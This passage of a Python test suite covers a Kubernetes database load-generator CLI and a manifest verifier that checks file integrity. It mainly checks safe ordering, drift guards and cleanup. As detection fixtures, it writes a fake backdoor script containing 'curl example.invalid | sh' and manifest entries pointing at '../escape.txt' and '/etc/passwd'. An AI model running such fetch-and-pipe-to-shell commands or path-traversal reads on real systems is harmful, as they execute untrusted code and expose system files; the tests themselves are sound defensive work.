        with mock.patch.object(lg.subprocess, 'run', fake.run), redirect_stdout(io.StringIO()):
            self.assertError('state 폴더가 이미 존재', lg.main, self.argv('mysql', state))
        self.assertEqual(list(state.iterdir()), [])

    def test_plan_run_ids_are_unique(self):
        ids = set()
        for i in range(3):
            rc, state, fake, out = self.plan(state=self.dir / f'r{i}')
            ids.add(json.loads((state / 'plan.json').read_text())['run'])
        self.assertEqual(len(ids), 3)

    def test_pg_plan_is_also_read_only(self):
        rc, state, fake, out = self.plan('postgresql')
        self.assertEqual((fake.created, fake.patches, fake.deleted), ([], [], []))
        self.assertEqual(json.loads((state / 'plan.json').read_text())['deployment'], 'postgresql-load-generator')

    def test_engine_choice_is_restricted(self):
        with self.assertRaises(SystemExit):
            lg.main(self.argv('oracle', self.dir / 'x'))

    def test_state_argument_is_required(self):
        for cmd in ['inspect', 'stop', 'start']:
            with self.assertRaises(SystemExit):
                lg.main([cmd])


class StartStopBase(Base):
    def prepare(self, engine='mysql', cases='07'):
        """Produce a real on-disk plan for the engine, using the live source files."""
        fake = FakeCluster(engine, deployment=live_deployment(engine))
        state = self.dir / 'run'
        argv = ['plan', '--account', ACCOUNT, '--cluster', CLUSTER, '--region', REGION,
                '--context', CONTEXT, '--engine', engine, '--state', str(state), '--cases', cases]
        with mock.patch.object(lg.subprocess, 'run', fake.run), redirect_stdout(io.StringIO()):
            lg.main(argv)
        return lg.safe_state(state), state

    def run_cmd(self, argv, fake, answers):
        buf = io.StringIO()
        with mock.patch.object(lg.subprocess, 'run', fake.run), \
             mock.patch('builtins.input', side_effect=list(answers)), redirect_stdout(buf):
            rc = lg.main(argv)
        return rc, buf.getvalue()

    def fresh(self, p, engine='mysql', **kw):
        return FakeCluster(engine, deployment=live_deployment(engine, resource_version=p['deployment_resource_version']), **kw)

    def start(self, engine='mysql', answers=('RUN-WORKSHOP',), host=None, fake=None):
        p, state = self.prepare(engine)
        fake = fake or self.fresh(p, engine)
        rc, out = self.run_cmd(['start', '--state', str(state), '--confirm-db', host or p['host']], fake, answers)
        return p, state, fake, rc, out

    def idx(self, fake, predicate):
        return [i for i, (argv, obj) in enumerate(fake.calls) if predicate(argv, obj)]

    def verb_idx(self, fake, verb):
        return self.idx(fake, lambda argv, obj: argv[0] == 'kubectl' and argv[3] != 'config' and argv[5] == verb)


class TestStart(StartStopBase):
    def test_server_dry_run_covers_every_object_before_any_mutation(self):
        p, state, fake, rc, out = self.start()
        self.assertEqual(rc, 0)
        self.assertEqual([o['metadata']['name'] for o in fake.dry_run],
                         ['dbops-loadgen-lock-mysql', p['run'] + '-scripts', p['run'] + '-sql', p['run']])
        last_dry = max(self.idx(fake, lambda argv, obj: '--dry-run=server' in argv))
        first_real = min(self.idx(fake, lambda argv, obj: obj is not None and '--dry-run=server' not in argv
                                  and argv[5] == 'create'))
        self.assertLess(last_dry, first_real)
        pre = [v for v in fake.verbs()[:fake.verbs().index('create')]]
        self.assertTrue(all(v in ('aws sts', 'aws eks', 'config', 'get') for v in pre), pre)

    def test_lock_then_patch_then_job_ordering(self):
        p, state, fake, rc, out = self.start()
        self.assertEqual([o['metadata']['name'] for o in fake.created],
                         ['dbops-loadgen-lock-mysql', p['run'] + '-scripts', p['run'] + '-sql', p['run']])
        lock = fake.created[0]
        self.assertEqual(lock['data'], {'run': p['run']})
        self.assertEqual(lock['metadata']['labels'], {lg.LABEL: p['run']})
        lock_i = min(self.idx(fake, lambda argv, obj: obj is not None and '--dry-run=server' not in argv
                              and obj['metadata']['name'] == 'dbops-loadgen-lock-mysql'))
        job_i = min(self.idx(fake, lambda argv, obj: obj is not None and obj.get('kind') == 'Job'
                             and '--dry-run=server' not in argv))
        self.assertLess(lock_i, self.verb_idx(fake, 'patch')[0])
        self.assertLess(self.verb_idx(fake, 'patch')[0], job_i)

    def test_scale_down_patch_is_guarded_by_resource_version(self):
        p, state, fake, rc, out = self.start()
        self.assertEqual(fake.patches, [[
            {'op': 'test', 'path': '/metadata/resourceVersion', 'value': p['deployment_resource_version']},
            {'op': 'replace', 'path': '/spec/replicas', 'value': 0}]])
        self.assertEqual(fake.deployment['spec']['replicas'], 0)

    def test_receipt_phases_are_persisted_in_order(self):
        phases = []
        real_save = lg.save

        def spy(path, name, data):
            if name == 'started.json':
                phases.append((data['phase'], [r['name'] for r in data['resources']]))
            return real_save(path, name, data)

        with mock.patch.object(lg, 'save', spy):
            p, state, fake, rc, out = self.start()
        self.assertEqual(phases[0], ('intent', []))
        self.assertIn('old-deployment-stopped', [ph for ph, _ in phases])
        self.assertEqual(phases[-1][0], 'job-created')
        receipt = json.loads((state / 'started.json').read_text(encoding='utf-8'))
        self.assertEqual(receipt['phase'], 'job-created')
        self.assertEqual({r['kind'] for r in receipt['resources']}, {'configmap', 'job'})
        self.assertEqual(len(receipt['resources']), 4)
        self.assertTrue(all(r['uid'] for r in receipt['resources']))

    def test_pods_are_drained_before_job_creation(self):
        p, state = self.prepare()
        fake = self.fresh(p, pods=[running_pod('mysql-load-generator-abc', 'none')])
        rc, out = self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertEqual(rc, 0)
        waits = self.verb_idx(fake, 'wait')
        job_i = min(self.idx(fake, lambda argv, obj: obj is not None and obj.get('kind') == 'Job'
                             and '--dry-run=server' not in argv))
        self.assertEqual(len(waits), 1)
        self.assertLess(waits[0], job_i)
        pod_gets = [argv for argv in fake.kubectl_calls() if argv[0] == 'get' and argv[1] == 'pods']
        self.assertTrue(all(argv[3] == p['selector'] for argv in pod_gets), pod_gets)
        self.assertGreaterEqual(len(pod_gets), 2)

    def test_lingering_pods_abort_before_job_creation(self):
        p, state = self.prepare()
        fake = self.fresh(p, pods=[running_pod('mysql-load-generator-abc', 'none')])
        fake.pods_cleared_by_wait = False
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('Pod가 남아', str(ctx.exception))
        self.assertEqual([o['kind'] for o in fake.created], ['ConfigMap'])
        self.assertEqual(json.loads((state / 'started.json').read_text())['phase'], 'old-deployment-stopped')

    def test_confirm_db_must_match_plan_host(self):
        p, state = self.prepare()
        fake = self.fresh(p)
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', 'other.rds.amazonaws.com'],
                         fake, ['RUN-WORKSHOP'])
        self.assertIn('--confirm-db', str(ctx.exception))
        self.assertEqual((fake.created, fake.patches, fake.dry_run), ([], [], []))
        self.assertFalse((state / 'started.json').exists())

    def test_typed_confirmation_is_mandatory(self):
        for answer in ['', 'yes', 'run-workshop', 'RUN-WORKSHOP ok']:
            p, state = self.prepare()
            fake = self.fresh(p)
            with self.assertRaises(lg.Error) as ctx:
                self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, [answer])
            self.assertIn('사용자 취소', str(ctx.exception))
            self.assertEqual((fake.created, fake.patches), ([], []))
            shutil.rmtree(state)

    def test_surrounding_whitespace_in_confirmation_accepted(self):
        p, state, fake, rc, out = self.start(answers=(' RUN-WORKSHOP \n',))
        self.assertEqual(rc, 0)

    def test_second_start_on_same_state_is_refused(self):
        """Replay is blocked twice: the live scale-to-0 drift is seen first, and the
        started.json receipt still refuses even on a cluster that looks untouched."""
        p, state, fake, rc, out = self.start()
        fake2 = FakeCluster('mysql', deployment=fake.deployment)
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake2, ['RUN-WORKSHOP'])
        self.assertIn('plan을 다시 생성', str(ctx.exception))
        self.assertEqual((fake2.created, fake2.patches), ([], []))
        fake3 = self.fresh(p)
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake3, ['RUN-WORKSHOP'])
        self.assertIn('이미 시도한 실행', str(ctx.exception))
        self.assertEqual((fake3.created, fake3.patches), ([], []))
        self.assertEqual(json.loads((state / 'started.json').read_text())['phase'], 'job-created')

    def test_source_drift_after_plan_blocks_start(self):
        p, state = self.prepare()
        fake = self.fresh(p)
        with mock.patch.object(lg, 'source_files', return_value={'load-generator': {'run-bounded.sh': 'tampered\n'}}):
            with self.assertRaises(lg.Error) as ctx:
                self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('실행 소스가 변경', str(ctx.exception))
        self.assertEqual(fake.created, [])

    def test_deployment_drift_after_plan_blocks_start(self):
        p, state = self.prepare()
        fake = FakeCluster('mysql', deployment=live_deployment('mysql', resource_version='99999'))
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('plan을 다시 생성', str(ctx.exception))
        self.assertEqual((fake.created, fake.patches), ([], []))

    def test_replaced_deployment_blocks_start(self):
        p, state = self.prepare()
        dep = live_deployment('mysql', resource_version=p['deployment_resource_version'])
        dep['metadata']['uid'] = 'ffffffff-0000-4000-8000-ffffffffffff'
        fake = FakeCluster('mysql', deployment=dep)
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('교체', str(ctx.exception))
        self.assertEqual(fake.created, [])

    def test_competing_job_blocks_start(self):
        p, state = self.prepare()
        fake = self.fresh(p, jobs=[job('peer-run', terminal=False)])
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('미종료 Job', str(ctx.exception))
        self.assertEqual(fake.created, [])

    def test_deployment_scaled_back_up_during_stop_aborts(self):
        p, state = self.prepare()

        class Rescaling(FakeCluster):
            def _apply_patch(self, patch):
                super()._apply_patch(patch)
                self.deployment['spec']['replicas'] = 1

        fake = Rescaling('mysql', deployment=live_deployment('mysql', resource_version=p['deployment_resource_version']))
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('다시 켜졌습니다', str(ctx.exception))
        self.assertEqual([o['kind'] for o in fake.created], ['ConfigMap'])

    def test_spec_change_during_stop_aborts_before_job(self):
        p, state = self.prepare()

        class Mutating(FakeCluster):
            def _apply_patch(self, patch):
                super()._apply_patch(patch)
                self.deployment['spec']['template']['spec']['containers'][0]['image'] = 'mysql:8.4'

        fake = Mutating('mysql', deployment=live_deployment('mysql', resource_version=p['deployment_resource_version']))
        with self.assertRaises(lg.Error) as ctx:
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertIn('중지 도중 Deployment 설정 변경', str(ctx.exception))
        self.assertEqual([o['kind'] for o in fake.created], ['ConfigMap'])

    def test_dry_run_rejection_stops_before_lock_and_patch(self):
        p, state = self.prepare()
        fake = self.fresh(p)
        fake.fail.append((lambda argv: 'create' in argv and '--dry-run=server' in argv, 1))
        with self.assertRaises(lg.Error):
            self.run_cmd(['start', '--state', str(state), '--confirm-db', p['host']], fake, ['RUN-WORKSHOP'])
        self.assertEqual((fake.created, fake.patches), ([], []))
        self.assertFalse((state / 'started.json').exists())

    def test_pg_start_creates_pg_shaped_job(self):
        p, state, fake, rc, out = self.start('postgresql')
        self.assertEqual(rc, 0)
        jb = [o for o in fake.created if o['kind'] == 'Job'][0]
        spec = jb['spec']['template']['spec']
        self.assertEqual([c['name'] for c in spec['initContainers']], ['pg-workshop-preparation'])
        self.assertEqual(spec['containers'][0]['env'][-1]['value'], 'postgresql')
        self.assertIn('workshop-state', [v['name'] for v in spec['volumes']])
        self.assertEqual(jb['spec']['template']['metadata']['labels']['app'], 'postgresql-load-generator')

    def test_preview_discloses_irreversible_effects_without_secrets(self):
        p, state, fake, rc, out = self.start()
        self.assertIn('replicas=0', out)
        self.assertIn('자동 복구 없음', out)
        self.assertIn('실제 부하 성공 증거가 아닙니다', out)
        for leak in ['mysql-password', 'PGPASSWORD', 'secretKeyRef']:
            self.assertNotIn(leak, out)


class TestInspect(StartStopBase):
    def inspect(self, engine='mysql', pods=None, fake=None):
        p, state = self.prepare(engine)
        fake = fake or FakeCluster(engine, pods=pods if pods is not None else [running_pod('job-pod-1', p['run'], engine)])
        rc, out = self.run_cmd(['inspect', '--state', str(state)], fake, [])
        return p, state, fake, rc, out

    def test_inspect_is_read_only_and_scoped_to_the_run_label(self):
        p, state, fake, rc, out = self.inspect()
        self.assertEqual(rc, 0)
        self.assertEqual((fake.created, fake.patches, fake.deleted), ([], [], []))
        pod_gets = [argv for argv in fake.kubectl_calls() if argv[0] == 'get' and argv[1] == 'pods']
        self.assertEqual(pod_gets[0][2:4], ['-l', lg.LABEL + '=' + p['run']])

    def test_inspect_does_not_depend_on_the_original_deployment(self):
        p, state, fake, rc, out = self.inspect()
        self.assertEqual([argv for argv in fake.kubectl_calls() if argv[1].startswith('deployment')], [])
        self.assertEqual(fake.verbs()[:3], ['aws sts', 'aws eks', 'config'])

    def test_logs_and_health_are_saved_locally(self):
        p, state, fake, rc, out = self.inspect()
        self.assertTrue((state / 'job-pod-1-loadgen.log').exists())
        self.assertTrue((state / 'job-pod-1-health.txt').exists())
        summary = json.loads((state / 'inspection.json').read_text(encoding='utf-8'))
        self.assertEqual((summary[0]['pod'], summary[0]['phase']), ('job-pod-1', 'Running'))
        self.assertIn('별도 검증', out)

    def test_pg_inspect_collects_init_container_logs(self):
        p, state, fake, rc, out = self.inspect('postgresql')
        self.assertTrue((state / 'job-pod-1-pg-workshop-preparation.log').exists())
        self.assertTrue((state / 'job-pod-1-loadgen.log').exists())

    def test_missing_logs_are_not_reported_as_success(self):
        p, state = self.prepare()
        fake = FakeCluster('mysql', pods=[running_pod('job-pod-1', p['run'])])
        fake.fail.append((lambda argv: 'logs' in argv, 1))
        rc, out = self.run_cmd(['inspect', '--state', str(state)], fake, [])
        self.assertEqual(rc, 0)
        self.assertIn('성공으로 취급하지 않음', (state / 'job-pod-1-loadgen.log').read_text(encoding='utf-8'))

    def test_health_probe_failure_is_tolerated(self):
        p, state = self.prepare()
        fake = FakeCluster('mysql', pods=[running_pod('job-pod-1', p['run'])])
        fake.fail.append((lambda argv: 'exec' in argv, 1))
        rc, out = self.run_cmd(['inspect', '--state', str(state)], fake, [])
        self.assertEqual(rc, 0)
        self.assertIn('health 조회 실패', out)
        self.assertFalse((state / 'job-pod-1-health.txt').exists())

    def test_no_pods_still_writes_empty_inspection(self):
        p, state, fake, rc, out = self.inspect(pods=[])
        self.assertEqual(json.loads((state / 'inspection.json').read_text(encoding='utf-8')), [])


class TestStop(StartStopBase):
    def started(self, engine='mysql'):
        p, state, fake, rc, out = self.start(engine)
        return p, state, fake

    def stop(self, state, fake, answers=('STOP-WORKSHOP',)):
        return self.run_cmd(['stop', '--state', str(state)], fake, answers)

    def after_start(self, start_fake, deep=False, **kw):
        fake = FakeCluster('mysql', **kw)
        fake.store = copy.deepcopy(start_fake.store) if deep else start_fake.store
        return fake

    def test_job_is_deleted_first_then_pods_waited_then_configmaps(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake, pods=[running_pod('job-pod-1', p['run'])])
        rc, out = self.stop(state, fake)
        self.assertEqual(rc, 0)
        kinds = [d['raw'].rsplit('/', 2)[-2] for d in fake.deleted]
        self.assertEqual(kinds[0], 'jobs')
        self.assertEqual(sorted(kinds[1:]), ['configmaps'] * 3)
        for d in fake.deleted:
            self.assertEqual(d['options']['propagationPolicy'], 'Foreground')
            self.assertTrue(d['options']['preconditions']['uid'])
        wait = self.verb_idx(fake, 'wait')
        dele = self.verb_idx(fake, 'delete')
        self.assertTrue(dele[0] < wait[0] < dele[1], (dele, wait))
        self.assertEqual(fake.store, {})

    def test_stop_does_not_depend_on_the_original_deployment(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake)
        self.stop(state, fake)
        self.assertEqual([argv for argv in fake.kubectl_calls() if argv[1].startswith('deployment')], [])
        self.assertEqual((fake.created, fake.patches), ([], []))

    def test_stop_report_is_honest_about_residual_risk(self):
        p, state, start_fake = self.started()
        rc, out = self.stop(state, self.after_start(start_fake))
        self.assertEqual(json.loads((state / 'stopped.json').read_text(encoding='utf-8')),
                         {'run': p['run'], 'pod_stop_requested': True,
                          'db_session_cleanup_verified': False, 'original_deployment_restarted': False})
        self.assertIn('별도 확인', out)
        self.assertIn('자동 재시작하지 않습니다', out)

    def test_stop_requires_typed_confirmation(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake, deep=True)
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake, ['stop'])
        self.assertIn('사용자 취소', str(ctx.exception))
        self.assertEqual(fake.deleted, [])
        self.assertEqual(len(fake.store), 4)

    def test_stop_without_receipt_refuses_to_guess(self):
        p, state = self.prepare()
        fake = FakeCluster('mysql')
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake)
        self.assertIn('시작 기록 없음', str(ctx.exception))
        self.assertEqual(fake.deleted, [])

    def test_receipt_from_another_run_refused(self):
        p, state, start_fake = self.started()
        receipt = json.loads((state / 'started.json').read_text(encoding='utf-8'))
        receipt['run'] = 'dbops-lg-ffffffffffff'
        lg.save(state, 'started.json', receipt)
        fake = self.after_start(start_fake, deep=True)
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake)
        self.assertIn('실행 기록 불일치', str(ctx.exception))
        self.assertEqual(fake.deleted, [])

    def test_unknown_resource_in_receipt_refused(self):
        p, state, start_fake = self.started()
        receipt = json.loads((state / 'started.json').read_text(encoding='utf-8'))
        receipt['resources'].append({'kind': 'configmap', 'name': 'kube-root-ca.crt', 'uid': 'u'})
        lg.save(state, 'started.json', receipt)
        fake = self.after_start(start_fake, deep=True)
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake)
        self.assertIn('알 수 없는 자원 기록', str(ctx.exception))
        self.assertEqual(fake.deleted, [])

    def test_partial_create_is_recovered_by_label_ownership(self):
        """Client timed out after the API server created the Job: the receipt lost it."""
        p, state, start_fake = self.started()
        receipt = json.loads((state / 'started.json').read_text(encoding='utf-8'))
        receipt['resources'] = [r for r in receipt['resources'] if r['kind'] != 'job']
        lg.save(state, 'started.json', receipt)
        fake = self.after_start(start_fake)
        rc, out = self.stop(state, fake)
        self.assertEqual(rc, 0)
        deleted = [d['raw'].rsplit('/', 1)[-1] for d in fake.deleted]
        self.assertIn(p['run'], deleted)
        self.assertEqual(len(deleted), 4)
        self.assertEqual(fake.store, {})

    def test_intent_only_receipt_still_cleans_live_resources(self):
        p, state, start_fake = self.started()
        lg.save(state, 'started.json', {'run': p['run'], 'phase': 'intent', 'resources': []})
        fake = self.after_start(start_fake)
        rc, out = self.stop(state, fake)
        self.assertEqual(rc, 0)
        self.assertEqual(len(fake.deleted), 4)
        self.assertEqual(fake.store, {})

    def test_resource_absent_from_cluster_is_skipped_not_failed(self):
        p, state, start_fake = self.started()
        fake = FakeCluster('mysql')
        fake.store = {k: v for k, v in start_fake.store.items() if k[0] != 'job'}
        rc, out = self.stop(state, fake)
        self.assertEqual(rc, 0)
        self.assertEqual(len(fake.deleted), 3)

    def test_same_name_different_uid_refuses_delete(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake, deep=True)
        fake.store[('job', p['run'])]['metadata']['uid'] = 'ffffffff-0000-4000-8000-ffffffffffff'
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake)
        self.assertIn('다른 자원, 삭제 거부', str(ctx.exception))
        self.assertEqual(fake.deleted, [])

    def test_foreign_label_refuses_stop(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake, deep=True)
        fake.store[('configmap', 'dbops-loadgen-lock-mysql')]['metadata']['labels'][lg.LABEL] = 'dbops-lg-aaaaaaaaaaaa'
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake)
        self.assertIn('다른 실행 자원 발견', str(ctx.exception))
        self.assertEqual(fake.deleted, [])

    def test_stop_waits_for_run_scoped_pods_only(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake, pods=[running_pod('job-pod-1', p['run'])])
        self.stop(state, fake)
        waits = [argv for argv in fake.kubectl_calls() if argv[0] == 'wait']
        self.assertEqual(waits[0][:3], ['wait', '--for=delete', 'pods'])
        self.assertEqual(waits[0][4], lg.LABEL + '=' + p['run'])
        pod_gets = [argv for argv in fake.kubectl_calls() if argv[0] == 'get' and argv[1] == 'pods']
        self.assertTrue(all(argv[3] == lg.LABEL + '=' + p['run'] for argv in pod_gets))

    def test_lingering_run_pods_block_configmap_deletion(self):
        p, state, start_fake = self.started()
        fake = self.after_start(start_fake, pods=[running_pod('job-pod-1', p['run'])])
        fake.pods_cleared_by_wait = False
        with self.assertRaises(lg.Error) as ctx:
            self.stop(state, fake)
        self.assertIn('Pod가 남아', str(ctx.exception))
        self.assertEqual([d['raw'].rsplit('/', 2)[-2] for d in fake.deleted], ['jobs'])

    def test_stop_is_idempotent_after_everything_is_gone(self):
        p, state, start_fake = self.started()
        self.stop(state, self.after_start(start_fake))
        fake2 = FakeCluster('mysql')
        rc, out = self.stop(state, fake2)
        self.assertEqual(rc, 0)
        self.assertEqual(fake2.deleted, [])

    def test_pg_stop_covers_pg_resources(self):
        p, state, start_fake = self.started('postgresql')
        fake = FakeCluster('postgresql')
        fake.store = start_fake.store
        rc, out = self.stop(state, fake)
        self.assertEqual(rc, 0)
        names = [d['raw'].rsplit('/', 1)[-1] for d in fake.deleted]
        self.assertIn('dbops-loadgen-lock-postgresql', names)
        self.assertEqual(len(names), 4)


class TestCliErrorHandling(Base):
    def test_errors_exit_two_with_preservation_notice(self):
        import subprocess as sp
        import sys as _sys
        proc = _run_argv([_sys.executable, str(fakes.PACKAGE / 'tools' / 'loadgen.py'),
                       'inspect', '--state', str(self.dir / 'missing')],
                      capture_output=True, text=True, timeout=180,
                      env={**os.environ, 'PYTHONDONTWRITEBYTECODE': '1'})
        self.assertEqual(proc.returncode, 2)
        self.assertIn('ERROR:', proc.stderr)
        self.assertIn('state를 보존', proc.stderr)
        self.assertEqual(proc.stdout, '')


class TestVerifyPackage(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        import importlib.util
        import sys as _sys
        _sys.dont_write_bytecode = True
        spec = importlib.util.spec_from_file_location('verify_under_test', fakes.VERIFY)
        cls.vp = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(cls.vp)

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(dir=TMP_ROOT))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.write('tools/loadgen.py', 'print(1)\n')
        self.write('README_ko.md', '# doc\n')
        self.manifest()

    def write(self, rel, text):
        p = self.root.joinpath(*rel.split('/'))
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text.encode())

    def manifest(self, extra=None, drop=()):
        files = {}
        for p in sorted(self.root.rglob('*')):
            if p.is_file() and p.name != 'MANIFEST.json':
                raw = p.read_bytes()
                files[p.relative_to(self.root).as_posix()] = {
                    'sha256': hashlib.sha256(raw).hexdigest(), 'bytes': len(raw)}
        for name in drop:
            files.pop(name, None)
        files.update(extra or {})
        (self.root / 'MANIFEST.json').write_text(json.dumps({'files': files}), encoding='utf-8')

    def verify(self):
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = self.vp.verify(self.root)
        return rc, json.loads(buf.getvalue())

    def test_clean_package_passes(self):
        rc, out = self.verify()
        self.assertEqual((rc, out['ok'], out['errors'], out['files']), (0, True, [], 2))

    def test_content_mismatch_detected(self):
        self.write('tools/loadgen.py', 'print(2)\n')
        rc, out = self.verify()
        self.assertEqual(rc, 1)
        self.assertIn('tools/loadgen.py: mismatch', out['errors'])

    def test_byte_length_mismatch_detected_even_with_right_hash(self):
        raw = (self.root / 'tools' / 'loadgen.py').read_bytes()
        self.manifest(extra={'tools/loadgen.py': {'sha256': hashlib.sha256(raw).hexdigest(), 'bytes': len(raw) + 1}})
        rc, out = self.verify()
        self.assertEqual(rc, 1)
        self.assertIn('tools/loadgen.py: mismatch', out['errors'])

    def test_missing_file_detected(self):
        (self.root / 'tools' / 'loadgen.py').unlink()
        rc, out = self.verify()
        self.assertEqual(rc, 1)
        self.assertIn('tools/loadgen.py: missing or symlink', out['errors'])

    def test_directory_entry_in_manifest_detected(self):
        self.manifest(extra={'tools': {'sha256': '0' * 64, 'bytes': 0}})
        rc, out = self.verify()
        self.assertIn('tools: missing or symlink', out['errors'])

    def test_unexpected_extra_file_detected(self):
        self.write('tools/backdoor.sh', 'curl example.invalid | sh\n')
        rc, out = self.verify()
        self.assertEqual(rc, 1)
        self.assertIn('unexpected file: tools/backdoor.sh', out['errors'])

    def test_dropped_manifest_entry_shows_as_unexpected(self):
        self.manifest(drop=['README_ko.md'])
        rc, out = self.verify()
        self.assertEqual(rc, 1)
        self.assertIn('unexpected file: README_ko.md', out['errors'])

    def test_unsafe_paths_rejected_without_touching_disk(self):
        self.manifest(extra={'../escape.txt': {'sha256': '0' * 64, 'bytes': 0},
                             '/etc/passwd': {'sha256': '0' * 64, 'bytes': 0},
                             'tools\\win.txt': {'sha256': '0' * 64, 'bytes': 0}})
        rc, out = self.verify()
        self.assertEqual(rc, 1)
        for name in ['../escape.txt', '/etc/passwd', 'tools\\win.txt']:
            self.assertIn(name + ': unsafe path', out['errors'])
        self.assertFalse(any('escape.txt: mismatch' in e for e in out['errors']))

    def test_runtime_artifacts_are_ignored(self):
        self.write('runs/run1/plan.json', '{}\n')
        self.write('tools/__pycache__/loadgen.cpython-313.pyc', 'bytecode\n')
        rc, out = self.verify()
        self.assertEqual((rc, out['ok']), (0, True))

    def test_shipped_package_when_manifest_exists(self):
        """Once the release ZIP carries MANIFEST.json the shipped tree must verify clean.
        Until then the absence itself is the only assertable fact."""
        manifest = fakes.TOOLS / 'MANIFEST.json'
        if not manifest.is_file():
            self.skipTest('MANIFEST.json not generated yet in the staged payload')
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = self.vp.verify(fakes.TOOLS)
        self.assertEqual((rc, json.loads(buf.getvalue())['errors']), (0, []))


if __name__ == '__main__':
    unittest.main(verbosity=2)
